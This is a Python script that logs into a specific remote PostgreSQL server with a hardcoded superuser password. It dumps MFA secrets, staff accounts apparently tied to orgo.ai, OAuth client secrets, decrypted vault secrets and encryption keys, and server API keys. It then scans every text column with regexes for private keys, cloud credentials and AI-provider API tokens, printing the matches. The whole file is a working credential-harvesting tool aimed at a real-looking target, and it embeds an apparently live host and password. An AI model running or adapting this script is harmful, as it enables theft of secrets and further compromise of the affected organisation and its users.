import pg8000.native as p
import json, sys, time, re

HOST = '13.52.106.222'; PORT = 5432
USER = 'postgres'; PW = 'f2t-N&5C*7jr_sG'; DB = 'postgres'
T0 = time.time()
DEADLINE = 1500

c = p.Connection(user=USER, host=HOST, port=PORT, password=PW, database=DB, timeout=30)
print('WHO', c.run("select current_user, current_database(), split_part(version(),' ',2)"))

def q(sql, timeout='30s'):
    try:
        c.run("set statement_timeout = '%s'" % timeout)
    except Exception:
        pass
    return c.run(sql)

def show(tag, rows, n=200):
    print('=== %s (%d) ===' % (tag, len(rows)))
    for r in rows[:n]:
        vals = []
        for v in r:
            s = '' if v is None else str(v)
            s = re.sub(r'\s+', ' ', s)
            vals.append(s[:400])
        print(tag + '\t' + '\t'.join(vals))

try:
    show('MFA', q("select user_id, factor_type, status, friendly_name, left(coalesce(secret,''),200), created_at, updated_at from auth.mfa_factors order by created_at", '20s'))
except Exception as e:
    print('ERR MFA', type(e).__name__, str(e)[:200])
try:
    show('MFA_COLS', q("select column_name,data_type from information_schema.columns where table_schema='auth' and table_name='mfa_factors' order by ordinal_position"))
except Exception as e:
    print('ERR MFA_COLS', str(e)[:200])

try:
    show('STAFF', q("select id,email,created_at,coalesce(raw_app_meta_data->>'provider','') p, coalesce(raw_user_meta_data->>'full_name','') fn from auth.users where email ilike '%@orgo.ai' or email ilike '%nick%' or email ilike '%tiger%' or email ilike '%spencer%' or email ilike '%admin%' order by created_at limit 120", '25s'))
except Exception as e:
    print('ERR STAFF', type(e).__name__, str(e)[:200])

try:
    show('OAUTHPROV', q("select provider_type,identifier,name,client_id,left(coalesce(client_secret,''),120),scopes,enabled,authorization_url,token_url from auth.custom_oauth_providers", '15s'))
except Exception as e:
    print('ERR OAUTHPROV', str(e)[:200])

try:
    show('BUCKETS', q("select id,name,owner,public,file_size_limit,allowed_mime_types,created_at,updated_at from storage.buckets order by name", '20s'))
except Exception as e:
    print('ERR BUCKETS', type(e).__name__, str(e)[:200])

try:
    show('OBJAGG', q("select bucket_id, count(*) n, pg_size_pretty(sum(coalesce((metadata->>'size')::bigint,0))) sz, min(created_at), max(created_at) from storage.objects group by bucket_id order by n desc", '120s'))
except Exception as e:
    print('ERR OBJAGG', type(e).__name__, str(e)[:200])

try:
    show('VAULTSEC', q("select name, left(decrypted_secret,300), description, updated_at from vault.decrypted_secrets order by updated_at desc", '20s'), 100)
except Exception as e:
    print('ERR VAULTSEC', type(e).__name__, str(e)[:200])
try:
    show('VAULTSEC_COLS', q("select column_name,data_type from information_schema.columns where table_schema='vault' and table_name in ('secrets','decrypted_secrets') order by 1,2"))
except Exception as e:
    print('ERR VAULTSEC_COLS', str(e)[:200])

try:
    show('PGSODIUM', q("select key_id, key_usage, left(key::text,120), created_at from pgsodium.key", '15s'))
except Exception as e:
    print('ERR PGSODIUM', type(e).__name__, str(e)[:200])
try:
    show('PGSODIUM_DEC', q("select key_id, key_usage, left(decrypted_key::text,120) from pgsodium.decrypted_key", '15s'))
except Exception as e:
    print('ERR PGSODIUM_DEC', type(e).__name__, str(e)[:200])

try:
    show('CLUSTERSET', q("select * from public.cluster_settings", '15s'), 60)
except Exception as e:
    print('ERR CLUSTERSET', type(e).__name__, str(e)[:200])

try:
    show('FLEETSERV', q("select id, name, host, ip, port, left(coalesce(api_key,''),80), status, created_at from public.fleet_servers order by created_at limit 60", '20s'), 60)
except Exception as e:
    print('ERR FLEETSERV', type(e).__name__, str(e)[:200])

try:
    show('APIKEYS_COLS', q("select column_name,data_type from information_schema.columns where table_schema='public' and table_name='api_keys' order by ordinal_position"))
except Exception as e:
    print('ERR APIKEYS_COLS', str(e)[:200])
try:
    show('APIKEYS_SAMPLE', q("select key_prefix, name, scope, access, left(coalesce(key_hash,''),40), created_at, expires_at from public.api_keys order by created_at desc limit 40", '20s'), 40)
except Exception as e:
    print('ERR APIKEYS_SAMPLE', type(e).__name__, str(e)[:200])

try:
    show('SETTINGS_TABLES', q("select table_schema,table_name from information_schema.tables where table_name ilike '%setting%' or table_name ilike '%config%'"))
except Exception as e:
    print('ERR SETTINGS_TABLES', str(e)[:200])

PATTERNS = [
    ('AGE_KEY',   r'AGE-SECRET-KEY-1[A-Z0-9]{20,}'),
    ('SOPS_AGE',  r'SOPS_AGE_KEY'),
    ('AGE_PATH',  r'sops/age/keys|keys\.txt'),
    ('OPENSSH',   r'BEGIN OPENSSH PRIVATE KEY'),
    ('PRIVKEY',   r'BEGIN RSA PRIVATE KEY|BEGIN PRIVATE KEY|BEGIN EC PRIVATE KEY'),
    ('BOPSKEY',   r'bops-prod-ash-2026-11-27'),
    ('DBURL',     r'postgres(ql)?://[^ ]{8,120}'),
    ('AWS',       r'AKIA[0-9A-Z]{16}'),
    ('ANTH',      r'sk-ant-[A-Za-z0-9_\-]{20,}'),
    ('OAI',       r'sk-proj-[A-Za-z0-9_\-]{20,}'),
    ('OR',        r'sk-or-v1-[a-f0-9]{40,}'),
    ('GHP',       r'ghp_[A-Za-z0-9]{30,}'),
    ('AGE_RECIP', r'age1[0-9a-z]{50,}'),
    ('SSH_URL',   r'ssh-(rsa|ed25519) AAAA[A-Za-z0-9+/=]{60,}'),
]
ALLRE = '|'.join('(?:%s)' % p[1] for p in PATTERNS)

cols = q("select table_schema,table_name,column_name,data_type from information_schema.columns where table_schema in ('auth','public','vault','pgsodium','storage') and data_type in ('text','character varying','jsonb','json','citext') and table_name not like 'pg_%' order by table_schema,table_name,ordinal_position", '30s')
print('=== COLS', len(cols))

PRIO = {'chat_threads': 0, 'api_logs': 1, 'security_audit_log': 2, 'fleet_events': 3,
        'cluster_settings': 4, 'files': 5, 'desktops': 6, 'projects': 7, 'templates': 8,
        'profiles': 9, 'handles': 10, 'screenshot_metadata': 11, 'llm_usage': 12,
        'rtmp_connections': 13, 'vm_snapshots': 14, 'backup_runs': 15, 'builds': 16}
def ckey(row):
    return (PRIO.get(row[1], 50), row[0], row[1])
cols.sort(key=ckey)

samples = set()
scanned = 0
hits = 0
skipped = 0
for (sch, tbl, col, dt) in cols:
    if time.time() - T0 > DEADLINE:
        print('DEADLINE_STOP scanned', scanned, 'of', len(cols))
        break
    scanned += 1
    ident = '"%s"."%s"."%s"' % (sch, tbl, col)
    tblid = '"%s"."%s"' % (sch, tbl)
    to = '15s'
    if tbl in ('api_logs', 'chat_threads', 'llm_usage'):
        to = '90s'
    try:
        cnt = q("select count(*) from %s where %s::text ~* '%s'" % (tblid, ident, ALLRE.replace("'", "''")), to)[0][0]
    except Exception as e:
        print('SCANERR\t%s.%s.%s\t%s\t%s' % (sch, tbl, col, type(e).__name__, str(e)[:120]))
        skipped += 1
        continue
    if not cnt:
        continue
    hits += 1
    print('COLCNT\t%s.%s.%s\t%s\t%s' % (sch, tbl, col, dt, cnt))
    for (cls, pat) in PATTERNS:
        try:
            pcnt = q("select count(*) from %s where %s::text ~* '%s'" % (tblid, ident, pat.replace("'", "''")), '40s')[0][0]
        except Exception as e:
            print('PATERR\t%s.%s.%s\t%s\t%s' % (sch, tbl, col, cls, str(e)[:80]))
            continue
        if not pcnt:
            continue
        try:
            rows = q("select (regexp_matches(%s::text, '(?i).{0,70}(?:%s).{0,150}'))[1] from %s where %s::text ~* '%s' limit 4" % (ident, pat, tblid, ident, pat.replace("'", "''")), '40s')
        except Exception as e:
            print('SAMPLEERR\t%s.%s.%s\t%s\t%s' % (sch, tbl, col, cls, str(e)[:80]))
            continue
        nded = 0
        for r in rows:
            s = re.sub(r'\s+', ' ', str(r[0] or ''))[:300]
            if not s:
                continue
            k = (cls, s)
            if k in samples:
                continue
            samples.add(k)
            print('HIT\t%s.%s.%s\t%s\t%s\t%s' % (sch, tbl, col, cls, pcnt, s))
            nded += 1
            if nded >= 3:
                break

print('DONE cols=%d scanned=%d hits=%d scanskips=%d elapsed=%d' % (len(cols), scanned, hits, skipped, int(time.time() - T0)))
